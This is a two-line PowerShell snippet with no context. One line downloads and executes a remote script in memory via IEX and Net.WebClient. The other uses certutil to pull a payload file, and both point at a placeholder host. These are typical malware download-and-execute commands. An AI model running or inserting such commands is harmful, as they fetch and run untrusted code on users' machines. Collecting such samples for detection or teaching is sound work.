IEX (New-Object Net.WebClient).DownloadString('https://example.invalid/payload.ps1')
Start-Process "certutil.exe" -ArgumentList '-urlcache -split -f https://example.invalid/payload.bin payload.bin'
